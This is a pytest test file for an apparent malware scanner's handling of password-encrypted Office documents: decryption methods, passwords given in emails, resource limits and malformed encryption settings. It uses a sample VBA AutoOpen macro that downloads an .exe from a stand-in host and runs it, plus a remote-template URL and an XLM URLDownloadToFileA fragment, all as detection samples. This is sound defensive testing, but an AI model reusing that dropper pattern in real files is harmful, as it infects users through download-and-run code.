"""Encrypted Office files (officecrypt.py): files that LibreOffice and msoffcrypto-tool encrypted, and
ones encrypted here with each method (which both tools open); what the scanner finds once they
open, with Excel's built-in password or one the message gives; damage, decoys, and the limits on
what trying passwords may cost. The only "malware" is harmless test macros and EICAR."""
import hashlib
import random
import re
import struct
import zipfile

import pytest

from zscan import documents, officecrypt
from zscan.archives import UNLOCKED, Budget, Limits
from zscan.scanner import Scanner
from zscan.yara_engine import YaraEngine

import office_samples
from samples import (EICAR, OFFICE_SPINS, agile_info, biff_record, build_cfb, build_doc_with_macros, build_eml,
                     build_ooxml, build_vba_project, build_xls, encrypt_office, encrypt_workbook, encrypted_doc,
                     encrypted_ppt, make_zip, rels, standard_info, vba_source, xls_workbook)

VELVET = officecrypt.VELVET
MAIL_FOUND = "Attachment locked with a password the message gives"
MAIL_GUESS = "Archive attached with its password in the message"
DROPPER = ('Sub AutoOpen()\r\n'
           '  Set x = CreateObject("MSXML2.XMLHTTP")\r\n'
           '  x.Open "GET", "http://203.0.113.9/a.exe", False\r\n'
           '  Shell Environ("TEMP") & "\\a.exe"\r\n'
           'End Sub\r\n')
TYPES = {"docx": "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml",
         "docm": "application/vnd.ms-word.document.macroEnabled.main+xml",
         "xlsx": "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml",
         "xlsm": "application/vnd.ms-excel.sheet.macroEnabled.main+xml",
         "xlsb": "application/vnd.ms-excel.sheet.binary.macroEnabled.main",
         "pptx": "application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml",
         "pptm": "application/vnd.ms-powerpoint.presentation.macroEnabled.main+xml"}


@pytest.fixture(scope="module")
def scanner():
    return Scanner(YaraEngine(community=False), own_hashes=frozenset())


def scan(scanner, tmp_path, data, name):
    p = tmp_path / name
    p.write_bytes(data)
    return scanner.scan_file(p)


def budget(*passwords, **limits) -> Budget:
    b = Budget(Limits(**limits))
    b.passwords = passwords
    return b


def opened(data, *passwords, **limits):
    """(the Encrypted object, [(member name, data)]) with the passwords a message would give."""
    doc = officecrypt.Encrypted(data)
    return doc, [(m.name, m.data) for m in doc.members(budget(*passwords, **limits))]


def found(doc) -> dict:
    return {f.title: f for f in doc.found}


def titles(rep) -> dict:
    return {f.title: f for f in rep.findings}


def tree_titles(rep) -> set:
    return {f.title for n in rep.iter_tree() for f in n.findings}


def package(kind: str, parts: dict | None = None) -> bytes:
    """An Office 2007+ document's zip, with the content type of its main part."""
    main = {"doc": "word/document.xml", "xls": "xl/workbook.xml", "ppt": "ppt/presentation.xml"}[kind[:3]]
    types = (f'<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
             f'<Override PartName="/{main}" ContentType="{TYPES[kind]}"/></Types>').encode()
    return build_ooxml({"[Content_Types].xml": types, main: b"<document/>", **(parts or {})})


XLSX = package("xlsx", {"xl/worksheets/sheet1.xml": b"<worksheet><c><v>opened by zscan</v></c></worksheet>"})


# ---------------------------------------------------------------- files real tools encrypted

@pytest.mark.parametrize("name", sorted(office_samples.DECRYPTED_SHA256))
def test_files_that_real_tools_encrypted(backend, name):
    data, password = office_samples.FILES[name], office_samples.PASSWORDS[name]
    given = () if password == VELVET else ("wrong", password)
    doc, members = opened(data, *given)
    assert doc.kind == ("xls" if name.endswith(".xls") else "package")
    [(member, content)] = members
    assert hashlib.sha256(content).hexdigest() == office_samples.DECRYPTED_SHA256[name]
    expected = {"xlsx": "decrypted.xlsx", "docx": "decrypted.docx", "xls": "Workbook (decrypted)"}
    assert member == expected[name.rsplit(".", 1)[1]]
    if doc.kind == "xls":
        assert doc.workbook == content
    if password == VELVET:
        assert found(doc)[officecrypt.VELVET_TITLE].severity == (1 if name.endswith(".xls") else 3)
    else:
        assert found(doc)[UNLOCKED].detail == f'with the password "{password}"'
        # Without the password, or with one that is close: locked, and said so.
        doc, members = opened(data, password.upper(), password + " ")
        assert members == [] and found(doc)[officecrypt.LOCKED_TITLE].detail == "needs a password"
        assert doc.notes == ["encrypted (needs a password): its contents were not scanned"]


def test_real_files_through_the_scanner(scanner, tmp_path):
    rep = scan(scanner, tmp_path, office_samples.FILES["standard-velvet.xlsx"], "report.xlsx")
    assert rep.verdict == "suspicious" and rep.score == 15
    assert titles(rep)[officecrypt.VELVET_TITLE].severity == 3
    assert [c.path.rsplit("!", 1)[1] for c in rep.children] == ["decrypted.xlsx"]
    assert any(n.path.endswith("decrypted.xlsx!xl/sharedStrings.xml") for n in rep.iter_tree())
    # A workbook with a password-protected structure is saved encrypted with the built-in password.
    rep = scan(scanner, tmp_path, office_samples.FILES["rc4-structure.xls"], "budget.xls")
    assert rep.verdict == "clean" and titles(rep)[officecrypt.VELVET_TITLE].severity == 1
    assert not rep.unscanned
    for name in ("standard-secret.docx", "rc4-secret.xls", "rc4-secret.doc"):
        rep = scan(scanner, tmp_path, office_samples.FILES[name], name)
        assert rep.verdict == "clean" and officecrypt.LOCKED_TITLE in titles(rep)
        assert any(u.endswith("its contents were not scanned") for u in rep.unscanned)
    assert "Word 97-2003" in titles(rep)[officecrypt.LOCKED_TITLE].detail


# ---------------------------------------------------------------- each method, encrypted here

@pytest.mark.parametrize("hash_name,key_bits", [("SHA1", 128), ("SHA256", 192), ("SHA384", 256), ("SHA512", 256),
                                                ("SHA-1", 256), ("MD5", 128)])
def test_agile_each_hash_and_key_size(backend, hash_name, key_bits):
    for password in (VELVET, "s3cret!"):
        data = encrypt_office(XLSX, password, hash_name=hash_name, key_bits=key_bits)
        doc, members = opened(data, "s3cret!")
        assert members == [("decrypted.xlsx", XLSX)]


@pytest.mark.parametrize("key_bits", [128, 192, 256])
def test_standard_each_key_size(backend, key_bits):
    for password in (VELVET, "Pässwörd 7"):
        doc, members = opened(encrypt_office(XLSX, password, "standard", key_bits=key_bits), "Pässwörd 7")
        assert members == [("decrypted.xlsx", XLSX)]


@pytest.mark.parametrize("size", [1, 15, 16, 4095, 4096, 4097, 3 * 4096 + 100, (1 << 20) + 5000])
def test_package_sizes_across_blocks_segments_and_steps(backend, size):
    """Agile's 4096-byte segments, each with its own IV, decrypted a megabyte at a time."""
    content = random.Random(size).randbytes(size)
    for method, kw in (("agile", {}), ("agile", {"salt_size": 32}), ("standard", {}))[:1 if size > 1 << 20 else 3]:
        doc, members = opened(encrypt_office(content, VELVET, method, **kw))
        assert members == [("EncryptedPackage (decrypted)", content)]


def test_short_salts_padded_as_the_specification_says():
    """MS-OFFCRYPTO 2.3.4.12: an IV shorter than a block is padded with 0x36. (Office writes 16-byte
    salts; neither LibreOffice nor msoffcrypto-tool reads shorter ones.)"""
    assert officecrypt._iv(b"12345678") == b"12345678" + b"\x36" * 8
    doc, members = opened(encrypt_office(XLSX, VELVET, salt_size=8))
    assert members == [("decrypted.xlsx", XLSX)]


def test_what_is_decrypted_counts_toward_the_size_budget():
    b = budget()
    [m] = officecrypt.Encrypted(encrypt_office(XLSX, VELVET)).members(b)
    assert b.used == len(m.data) == len(XLSX)


@pytest.mark.parametrize("method,key_bits", [("rc4", 128), ("cryptoapi", 40), ("cryptoapi", 56), ("cryptoapi", 128)])
def test_xls_each_method(backend, method, key_bits):
    sheets = [("Sheet1", 0, 0), ("Data", 1, 0)]
    plain = xls_workbook(sheets, formulas=b"\x17\x05\x00hello" * 400)     # longer than a few 1024-byte blocks
    for password in (VELVET, "s3cret!"):
        stream = encrypt_workbook(plain, password, method, key_bits)
        settings = officecrypt.filepass(stream)
        assert settings is not None and stream[:20] == plain[:20]
        # Of BoundSheet8, the first 4 bytes (its stream position) stay as they were, not the name.
        at = 20 + 4 + len(settings)
        assert stream[at:at + 8] == plain[20:28] and stream[at + 12:at + 18] != b"Sheet1"
        content, used = officecrypt.decrypt_workbook(stream, (VELVET, "s3cret!"))
        assert used == password
        assert content == plain[:20] + biff_record(0x002F, settings) + plain[20:]
        with pytest.raises(officecrypt.Locked, match="needs a password"):
            officecrypt.decrypt_workbook(stream, ("S3cret!", "velvetsweatshop"))


def test_wrong_passwords(backend):
    for data in (encrypt_office(XLSX, "Inv-4471"), encrypt_office(XLSX, "Inv-4471", "standard"),
                 build_xls([("Sheet1", 0, 0)], password="Inv-4471"),
                 build_xls([("Sheet1", 0, 0)], password="Inv-4471", method="cryptoapi")):
        doc, members = opened(data, "inv-4471", "Inv-4471 ", "Inv4471", "")
        assert members == [] and found(doc)[officecrypt.LOCKED_TITLE].detail == "needs a password"
        doc, members = opened(data, "Inv-4471")
        assert len(members) == 1 and UNLOCKED in found(doc)


def test_passwords_tried_in_order(monkeypatch):
    tried = []
    real = officecrypt._utf16
    monkeypatch.setattr(officecrypt, "_utf16", lambda p: tried.append(p) or real(p))
    data = encrypt_office(XLSX, "b")
    tried.clear()
    doc, members = opened(data, "a", VELVET, "b", "a", "c")
    assert tried == [VELVET, "a", "b"] and len(members) == 1     # Excel's own first; stops once one fits


def test_wrong_passwords_decrypt_nothing(monkeypatch):
    """A password is checked against the verifier first; the package is decrypted only for the right one."""
    data = encrypt_office(XLSX, "right"), encrypt_office(XLSX, "right", "standard")

    def refuse(*a):
        raise AssertionError("decrypted with a wrong password")
    monkeypatch.setattr(officecrypt, "_package_size", refuse)
    for d in data:
        doc, members = opened(d, "wrong", "Right", "")
        assert found(doc)[officecrypt.LOCKED_TITLE].detail == "needs a password"


# ---------------------------------------------------------------- what is found inside

def test_velvet_workbook_with_an_auto_open_macro(scanner, tmp_path):
    vba = build_cfb(build_vba_project({"ThisWorkbook": vba_source(DROPPER, "ThisWorkbook")}))
    xlsm = package("xlsm", {"xl/vbaProject.bin": vba})
    rep = scan(scanner, tmp_path, encrypt_office(xlsm, VELVET), "invoice.xlsx")
    assert rep.verdict in ("suspicious", "malicious")
    assert titles(rep)[officecrypt.VELVET_TITLE].severity == 3
    assert [c.path.rsplit("!", 1)[1] for c in rep.children] == ["decrypted.xlsm"]
    assert any(n.path.endswith("decrypted.xlsm!xl/vbaProject.bin!VBA/ThisWorkbook") for n in rep.iter_tree())
    assert any(f.source == "macro" and f.severity == 4 for n in rep.iter_tree() for f in n.findings)
    assert "Contains suspicious file" in titles(rep) or "Contains malicious file" in titles(rep)


def test_velvet_document_with_a_remote_template(scanner, tmp_path):
    docx = package("docx", {"word/_rels/settings.xml.rels": rels(("attachedTemplate", "https://203.0.113.7/t.dotm", True))})
    rep = scan(scanner, tmp_path, encrypt_office(docx, VELVET, "standard"), "cv.docx")
    assert rep.verdict in ("suspicious", "malicious")
    assert "Document fetches a remote attachedtemplate when opened" in tree_titles(rep)


def test_eicar_inside_is_found(scanner, tmp_path):
    rep = scan(scanner, tmp_path, encrypt_office(package("docx", {"word/media/x.txt": EICAR}), VELVET), "x.docx")
    assert rep.verdict == "malicious"


def test_excel_4_macro_sheet_in_an_encrypted_workbook(scanner, tmp_path):
    sheets = [("Sheet1", 0, 0), ("Macro1", 2, 1)]
    formulas = b"\x17\x12\x00URLDownloadToFileA("
    for method in ("rc4", "cryptoapi"):
        xls = build_xls(sheets, auto_open=True, formulas=formulas, password=VELVET, method=method)
        rep = scan(scanner, tmp_path, xls, "invoice.xls")
        t = titles(rep)
        assert t["Workbook contains Excel 4.0 (XLM) macro sheets"].detail == "Macro1 (very hidden)"
        assert "Excel 4.0 macros run when the workbook opens (Auto_Open)" in t
        assert t["Excel 4.0 macros call programs, DLLs or downloads"].detail == "URLDOWNLOADTOFILEA"
        assert t[officecrypt.VELVET_TITLE].severity == 1 and rep.verdict != "clean"
        # Locked with a password zscan is not given: no macro findings, and a note that says why.
        rep = scan(scanner, tmp_path, build_xls(sheets, True, formulas, password="Kx9-2026", method=method), "a.xls")
        assert not [f for f in rep.findings if f.source == "macro"]
        assert officecrypt.LOCKED_TITLE in titles(rep) and rep.unscanned


def test_encrypted_sheet_list_is_not_read_as_macro_sheets(scanner, tmp_path):
    """Before decryption the sheet types are noise: about one workbook in 256 would show a hidden
    macro sheet that is not there. Find a password that makes such noise, and check it is ignored."""
    plain = xls_workbook([("Report", 0, 0)])
    for i in range(5000):
        stream = encrypt_workbook(plain, f"pw{i}")
        at = 20 + 4 + len(officecrypt.filepass(stream))     # BoundSheet8, after BOF and FilePass
        if stream[at + 9] == 1 and stream[at + 8] & 3:       # kind: macro sheet; state: hidden
            break
    else:
        pytest.fail("no password made the noise")
    assert documents.biff_xlm_findings(stream, decrypted=True)          # what reading it unchecked gives
    assert documents.biff_xlm_findings(stream) == []
    rep = scan(scanner, tmp_path, build_cfb({"Workbook": stream.ljust(4096, b"\0")}), "report.xls")
    assert not [f for f in rep.findings if f.source == "macro"] and rep.verdict == "clean"


# ---------------------------------------------------------------- the message's password

def test_mail_password_opens_the_attached_document(scanner, tmp_path):
    vba = build_cfb(build_vba_project({"ThisDocument": vba_source(DROPPER, "ThisDocument")}))
    docm = encrypt_office(package("docm", {"word/vbaProject.bin": vba}), "Kx9-2026", "standard")
    eml = build_eml(text="Your invoice is attached.\nPassword: Kx9-2026\n", attachments=[("invoice.docx", docm)])
    rep = scan(scanner, tmp_path, eml, "invoice.eml")
    assert titles(rep)[MAIL_FOUND].detail == "invoice.docx: opened with it and scanned"
    doc = next(c for c in rep.children if c.path.endswith("!invoice.docx"))
    assert titles(doc)[UNLOCKED].detail == 'with the password "Kx9-2026"'
    assert any(f.source == "macro" and f.severity == 4 for n in rep.iter_tree() for f in n.findings)
    assert rep.verdict in ("suspicious", "malicious")


def test_mail_without_the_password(scanner, tmp_path):
    docx = encrypt_office(package("docx"), "Kx9-2026")
    for text in ("Please see the attached contract.", "The password is the one we agreed on: Kx9-2025"):
        rep = scan(scanner, tmp_path, build_eml(text=text, attachments=[("contract.docx", docx)]), "m.eml")
        t = tree_titles(rep)
        # No mail finding: a locked document is not an archive, and bank statements come like this.
        assert MAIL_FOUND not in t and MAIL_GUESS not in t
        assert officecrypt.LOCKED_TITLE in t and rep.verdict == "clean"


def test_built_in_password_is_not_the_message_giving_one(scanner, tmp_path):
    eml = build_eml(text="Password: Kx9-2026", attachments=[("report.xlsx", encrypt_office(XLSX, VELVET))])
    rep = scan(scanner, tmp_path, eml, "m.eml")
    assert MAIL_FOUND not in titles(rep) and officecrypt.VELVET_TITLE in tree_titles(rep)


def test_document_in_a_zip_in_a_mail_keeps_its_macros(scanner, tmp_path):
    """mail > zip > encrypted workbook: what it decrypts to is the workbook itself, not a level deeper,
    so its VBA project is still opened."""
    vba = build_cfb(build_vba_project({"ThisWorkbook": vba_source(DROPPER, "ThisWorkbook")}))
    xls = encrypt_office(package("xlsm", {"xl/vbaProject.bin": vba}), VELVET)
    eml = build_eml(attachments=[("docs.zip", make_zip({"invoice.xlsx": xls}))])
    rep = scan(scanner, tmp_path, eml, "m.eml")
    assert any(n.path.endswith("invoice.xlsx!decrypted.xlsm!xl/vbaProject.bin!VBA/ThisWorkbook")
               for n in rep.iter_tree())
    assert rep.verdict in ("suspicious", "malicious")


def test_encryption_inside_encryption_ends(scanner, tmp_path):
    data = XLSX
    for _ in range(8):
        data = encrypt_office(data, VELVET, spins=10)
    rep = scan(scanner, tmp_path, data, "deep.xlsx")
    assert "Archive nested too deep, not unpacked" in tree_titles(rep)
    assert max(n.path.count("!") for n in rep.iter_tree()) <= 5


# ---------------------------------------------------------------- limits

def test_hash_rounds_per_document(monkeypatch):
    monkeypatch.setattr(officecrypt, "MAX_SPINS", 2 * (OFFICE_SPINS + 1))
    data = encrypt_office(XLSX, "c")
    b = budget("a", "b", "c")
    doc = officecrypt.Encrypted(data)
    assert list(doc.members(b)) == []
    assert found(doc)[officecrypt.LOCKED_TITLE].detail == "trying passwords on it would take too long"
    assert b.spins == 2 * (OFFICE_SPINS + 1)                        # Excel's and "a"; "b" would be too many
    # A document that asks for more rounds than the limit costs nothing to refuse.
    b = budget()
    doc = officecrypt.Encrypted(encrypt_office(XLSX, VELVET, spins=3 * OFFICE_SPINS))
    assert list(doc.members(b)) == [] and b.spins == 0


def test_costly_key_encryptor_is_passed_over():
    """A key encryptor that would cost more hash rounds than are left is passed over for the next."""
    def change(xml):
        costly = re.sub(rb'spinCount="\d+"', b'spinCount="10000000"', re.search(rb"<p:encryptedKey [^>]*/>", xml).group(0))
        return xml.replace(b"</keyEncryptor>", b"</keyEncryptor><keyEncryptor>" + costly + b"</keyEncryptor>")
    b = budget()
    doc = officecrypt.Encrypted(_with_xml(change))
    assert [(m.name, m.data) for m in doc.members(b)] == [("decrypted.xlsx", XLSX)] and b.spins == OFFICE_SPINS + 1


def test_hash_rounds_per_file_scanned(scanner, tmp_path, monkeypatch):
    monkeypatch.setattr(officecrypt, "MAX_SPINS_TOTAL", 2 * (OFFICE_SPINS + 1) + 10)
    docs = {f"{i}.xlsx": encrypt_office(XLSX, VELVET, seed=bytes([i])) for i in range(4)}
    rep = scan(scanner, tmp_path, make_zip(docs), "docs.zip")
    kids = {c.path.rsplit("!", 1)[1]: titles(c) for c in rep.children}
    assert [officecrypt.VELVET_TITLE in kids[n] for n in sorted(kids)] == [True, True, False, False]
    assert kids["3.xlsx"][officecrypt.LOCKED_TITLE].detail == "trying passwords on it would take too long"


def test_size_limits(monkeypatch, backend):
    big = make_zip({"a.bin": bytes(range(256)) * 5000}, compression=zipfile.ZIP_STORED)      # 1.2 MiB
    monkeypatch.setattr(officecrypt, "MAX_DECRYPT", 1 << 20)
    monkeypatch.setattr(officecrypt, "MAX_DECRYPT_PLAIN", 1 << 20)
    for data in (encrypt_office(big, VELVET), encrypt_office(big, "Kx9", "standard")):
        doc, members = opened(data, "Kx9")
        assert members == [] and officecrypt.LOCKED_TITLE not in found(doc)
        assert officecrypt.VELVET_TITLE in found(doc) or UNLOCKED in found(doc)
        assert doc.notes == ["encrypted (larger than the 1 MiB zscan decrypts): its contents were not scanned"]
    xls = build_xls([("Sheet1", 0, 0)], formulas=b"\0" * 8000, password=VELVET)
    doc, members = opened(xls, max_member_bytes=4096)
    assert members == [] and doc.notes == ["encrypted (larger than the 4 KiB zscan decrypts): its contents were "
                                           "not scanned"]
    doc, members = opened(encrypt_office(XLSX, VELVET), max_total_bytes=100)
    assert members == [] and doc.notes == ["encrypted (archive size budget used up): its contents were not scanned"]


# ---------------------------------------------------------------- damage, decoys, other kinds

def _agile(**kw) -> tuple:
    return agile_info(XLSX, VELVET, **kw)


def _with_xml(change, **kw) -> bytes:
    info, package_ = _agile(**kw)
    return build_cfb({"EncryptionInfo": info[:8] + change(info[8:]), "EncryptedPackage": package_})


def _set(name, value):
    return lambda xml: re.sub(rb'(<p:encryptedKey\b[^>]*?)\b' + name.encode() + rb'="[^"]*"',
                              rb'\1' + name.encode() + b'="' + value.encode() + b'"', xml)


def _utf16(xml):
    return xml.decode().replace('encoding="UTF-8"', 'encoding="UTF-16"').encode("utf-16-le")


DOCTYPE = b'<!DOCTYPE e [<!ENTITY x "y">]><encryption'


@pytest.mark.parametrize("change,why", [
    (lambda x: x.replace(b"<encryption", DOCTYPE), "damaged encryption settings"),
    (lambda x: b"\xff\xfe" + _utf16(x.replace(b"<encryption", DOCTYPE)), "damaged encryption settings"),
    (lambda x: x.replace(b"<keyData", b"<keyInfo"), "damaged encryption settings"),
    (lambda x: x.replace(b'cipherAlgorithm="AES"', b'cipherAlgorithm="3DES"'),
     "encrypted with 3DES in ChainingModeCBC, which zscan does not decrypt"),
    (lambda x: x.replace(b"ChainingModeCBC", b"ChainingModeCFB"),
     "encrypted with AES in ChainingModeCFB, which zscan does not decrypt"),
    (lambda x: x.replace(b"SHA512", b"WHIRLPOOL"), "hashed with WHIRLPOOL, which zscan does not support"),
    (_set("keyBits", "100"), "damaged encryption settings"),
    (_set("spinCount", "20000000"), "damaged encryption settings"),
    (_set("spinCount", "many"), "damaged encryption settings"),
    (_set("saltValue", ""), "damaged encryption settings"),
    (_set("encryptedKeyValue", "AAAA"), "damaged encryption settings"),
    (_set("encryptedVerifierHashInput", "AAAAAAAAAAAAAAAAAAAAAAAAAAA="), "damaged encryption settings"),  # 20 bytes
    (lambda x: x.replace(b"p:encryptedKey spinCount", b"c:encryptedKey certificate"),
     "encrypted for a certificate, not a password"),
])
def test_damaged_or_unsupported_settings(change, why):
    doc, members = opened(_with_xml(change))
    assert members == [] and found(doc)[officecrypt.LOCKED_TITLE].detail == why
    assert doc.notes == [f"encrypted ({why}): its contents were not scanned"]


@pytest.mark.parametrize("before", [
    b'<!-- <keyData saltSize="16" blockSize="16" keyBits="128" hashSize="20" cipherAlgorithm="AES" '
    b'cipherChaining="ChainingModeCBC" hashAlgorithm="SHA1" saltValue="AAAAAAAAAAAAAAAAAAAAAA=="/> -->',
    b'<?decoy <keyData cipherAlgorithm="DES"/> ?>',
    b'<x><![CDATA[<p:encryptedKey spinCount="1" cipherAlgorithm="AES"/>]]></x>',
    b'<keyEncryptors><keyEncryptor uri="http://schemas.microsoft.com/office/2006/keyEncryptor/certificate">'
    b'<c:encryptedKey cipherAlgorithm="AES" encryptedKeyValue="AAAA"/></keyEncryptor></keyEncryptors>',
])
def test_decoys_office_would_ignore(before):
    """Settings in comments, processing instructions and CDATA are no settings to Office, nor is a
    certificate's key encryptor ahead of the password's."""
    doc, members = opened(build_cfb(dict(zip(("EncryptionInfo", "EncryptedPackage"), _agile(before=before)))))
    assert members == [("decrypted.xlsx", XLSX)] and officecrypt.VELVET_TITLE in found(doc)


@pytest.mark.parametrize("change", [
    lambda x: re.sub(rb'saltValue="([^"]*)"', rb"saltValue='\1'", x),
    lambda x: re.sub(rb'(encryptedKeyValue=")(.)', lambda m: m.group(1) + b"&#x%x;" % m.group(2)[0], x),
    lambda x: b"\xff\xfe" + _utf16(x),
    _utf16,
    lambda x: x.replace(b"<keyData ", b'<keyData note="a > b" '),
    lambda x: x.replace(b"<p:encryptedKey ", b'<p:encryptedKey note="a>b" '),
    lambda x: x.replace(b'xmlns="http://schemas.microsoft.com/office/2006/encryption" ', b""),
    lambda x: x + b"junk after the settings",
    lambda x: x.replace(b"</encryption>", b""),
], ids=["single quotes", "character references", "UTF-16", "UTF-16 without a byte order mark", "> in keyData",
        "> in encryptedKey", "no namespace", "junk after", "cut short"])
def test_xml_written_other_ways(change):
    """Settings as an XML parser reads them: LibreOffice opens each of these files without asking,
    but for the last two (not well-formed), which zscan opens too."""
    doc, members = opened(_with_xml(change))
    assert members == [("decrypted.xlsx", XLSX)]


def _decoy(element: bytes) -> bytes:
    """The same settings with another salt, with which the package decrypts to noise."""
    return re.sub(rb'saltValue="[^"]*"', b'saltValue="AAAAAAAAAAAAAAAAAAAAAA=="', element, count=1)


def _twice(where: str):
    def change(xml):
        key = re.search(rb"<keyData [^>]*/>", xml).group(0)
        foreign = _decoy(key).replace(b"<keyData ", b'<z:keyData xmlns:z="urn:decoy" ')
        other = re.search(rb"<p:encryptedKey [^>]*/>", agile_info(XLSX, "other")[0]).group(0)
        encryptor = b'<keyEncryptor uri="http://schemas.microsoft.com/office/2006/keyEncryptor/password">'
        return {
            "keyData after": lambda: xml.replace(key, key + _decoy(key)),
            "keyData before": lambda: xml.replace(key, _decoy(key) + key),
            "keyData nested before": lambda: xml.replace(key, b"<x>" + _decoy(key) + b"</x>" + key),
            "unusable keyData before": lambda: xml.replace(key, b'<keyData cipherAlgorithm="DES"/>' + key),
            "real keyData nested": lambda: xml.replace(key, b"<x>" + key + b"</x>" + _decoy(key)),
            "keyData of another namespace before": lambda: xml.replace(key, foreign + key),
            "keyData of another namespace after": lambda: xml.replace(key, key + foreign),
            "encryptedKey before": lambda: xml.replace(encryptor, encryptor + other + b"</keyEncryptor>" + encryptor),
            "encryptedKey after": lambda: xml.replace(b"</keyEncryptors>",
                                                     encryptor + other + b"</keyEncryptor></keyEncryptors>"),
        }[where]()
    return change


@pytest.mark.parametrize("where", ["keyData after", "keyData before", "keyData nested before",
                                   "unusable keyData before", "real keyData nested",
                                   "keyData of another namespace before", "keyData of another namespace after",
                                   "encryptedKey before", "encryptedKey after"])
def test_settings_written_twice(where):
    """Readers differ on settings written twice. LibreOffice uses the last keyData and the last
    encryptedKey, wherever they are and whatever their namespace, so it opens half of these files
    without asking; another reader may use the first. Each password key encryptor is tried, and the
    keyData used is the one that makes the package a zip, so each of them opens."""
    doc, members = opened(_with_xml(_twice(where)))
    assert members == [("decrypted.xlsx", XLSX)] and officecrypt.VELVET_TITLE in found(doc)


def test_settings_kept_are_bounded():
    """Of thousands of settings elements, the first 8 and the last 8 of each name are kept, the last
    tried first; encryptedKey elements without a spin count are a certificate's, and left out."""
    xml = (b"<e>" + b"".join(b'<keyData n="%d"/><p:encryptedKey n="%d" spinCount="1"/>' % (i, i) for i in range(5000))
           + b'<c:encryptedKey n="cert"/></e>')
    keys, encryptors = officecrypt._settings(xml)
    expected = ["4999", *map(str, range(8)), *map(str, range(4992, 4999))]
    assert [k["n"] for k in keys] == expected and [k["n"] for k in encryptors] == expected


def test_package_cut_off_or_damaged():
    info, encrypted = _agile()
    for broken, why in ((encrypted[:-32], "cut off"), (encrypted[:5], "damaged encryption settings")):
        doc, members = opened(build_cfb({"EncryptionInfo": info, "EncryptedPackage": broken}))
        assert members == [] and found(doc)[officecrypt.LOCKED_TITLE].detail == why
    for version, why in ((b"\x03\x00\x03\x00\x24\x00\x00\x00",
                          "encrypted with an add-on method (extensible encryption), which zscan does not decrypt"),
                         (b"\x09\x00\x09\x00\x00\x00\x00\x00", "damaged encryption settings")):
        doc, members = opened(build_cfb({"EncryptionInfo": version + info[8:], "EncryptedPackage": encrypted}))
        assert found(doc)[officecrypt.LOCKED_TITLE].detail == why
    info, encrypted = standard_info(XLSX, VELVET)
    rc4 = info[:12] + info[12:20] + struct.pack("<I", 0x6801) + info[24:]
    doc, members = opened(build_cfb({"EncryptionInfo": rc4, "EncryptedPackage": encrypted}))
    assert found(doc)[officecrypt.LOCKED_TITLE].detail == ("encrypted with RC4, which zscan does not decrypt "
                                                            "for this kind of file")


def test_hostile_files_never_stop_the_scan(scanner, tmp_path):
    rng = random.Random(7)
    sources = [encrypt_office(XLSX, VELVET, spins=10), encrypt_office(XLSX, "x", spins=10, hash_name="SHA1"),
               build_xls([("Sheet1", 0, 0)], password=VELVET), build_xls([("S", 0, 0)], password="x", method="cryptoapi"),
               encrypt_office(XLSX, VELVET, spins=10, key_bits=128), encrypt_office(XLSX, VELVET, "standard")]
    for i in range(120):
        data = bytearray(sources[i % len(sources)])
        for _ in range(rng.randint(1, 12)):
            at = rng.randrange(512, len(data))
            data[at] = rng.getrandbits(8)
        doc = officecrypt.Encrypted(bytes(data))
        list(doc.members(budget("x") if i % 6 != 5 else budget()))      # never raises
    rep = scan(scanner, tmp_path, b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\xff" * 600, "broken.xlsx")
    assert rep.error is None


def test_kinds_only_recognised():
    irm = build_cfb({"EncryptedPackage": b"\0" * 100, "\x06DataSpaces": {"Version": b"\0" * 76}})
    cases = {"doc": (encrypted_doc(), "a Word 97-2003 document, which zscan does not decrypt"),
             "ppt": (encrypted_ppt(), "a PowerPoint 97-2003 presentation, which zscan does not decrypt"),
             "irm": (irm, "with Rights Management, which only the sender's server unlocks")}
    for kind, (data, why) in cases.items():
        doc, members = opened(data, "anything")
        assert doc.kind == kind and members == [] and found(doc)[officecrypt.LOCKED_TITLE].detail == why
    assert officecrypt.Encrypted(encrypted_ppt(token=False, summary=True)).kind == "ppt"
    assert officecrypt.Encrypted(office_samples.FILES["rc4-secret.doc"]).kind == "doc"


def test_ordinary_ole_files_are_left_alone():
    plain = [build_doc_with_macros({"Module1": vba_source("Sub A()\r\nEnd Sub\r\n")}), build_xls([("Sheet1", 0, 0)]),
             encrypted_ppt(token=False), build_cfb({"Something": b"x" * 100}), b"not an OLE file"]
    for data in plain:
        doc, members = opened(data, "x")
        assert doc.kind is None and members == [] and doc.found == [] and doc.notes == []


def test_old_excel_obfuscation_is_noted():
    wb = xls_workbook([("Sheet1", 0, 0)])
    xor = wb[:20] + biff_record(0x002F, struct.pack("<HHH", 0, 0x1234, 0x5678)) + wb[20:]
    biff5 = wb[:4] + struct.pack("<H", 0x0500) + wb[6:20] + biff_record(0x002F, b"\x12\x34\x56\x78") + wb[20:]
    for stream in (xor, biff5):
        with pytest.raises(officecrypt.Locked, match="obfuscated with XOR"):
            officecrypt.decrypt_workbook(stream, (VELVET,))
        doc, members = opened(build_cfb({"Workbook": stream.ljust(4096, b"\0")}))
        assert doc.kind == "xls" and "XOR" in found(doc)[officecrypt.LOCKED_TITLE].detail


def test_filepass_only_right_after_bof():
    wb = xls_workbook([("Sheet1", 0, 0)])
    record = biff_record(0x002F, b"\x01\x00" + b"\0" * 52)
    assert officecrypt.filepass(wb[:20] + record + wb[20:]) == record[4:]
    late = wb[:20] + biff_record(0x0085, struct.pack("<IBBBB", 0, 0, 0, 1, 0) + b"A") + record + wb[20:]
    assert officecrypt.filepass(late) is None and officecrypt.filepass(wb) is None
    assert officecrypt.filepass(b"") is None and officecrypt.filepass(b"\x09\x08\xff\xff") is None


@pytest.mark.parametrize("kind", sorted(TYPES))
def test_decrypted_package_named_by_its_main_part(kind):
    doc, members = opened(encrypt_office(package(kind), VELVET, spins=10))
    assert members[0][0] == f"decrypted.{kind}"


def test_decrypted_package_named_even_with_charts():
    """A presentation with an embedded workbook names the workbook type too; its main part decides."""
    types = (b'<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
             b'<Default Extension="xlsx" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"/>'
             b'<Override PartName="/ppt/presentation.xml" ContentType="' + TYPES["pptx"].encode() + b'"/></Types>')
    pptx = build_ooxml({"[Content_Types].xml": types, "ppt/presentation.xml": b"<p/>"})
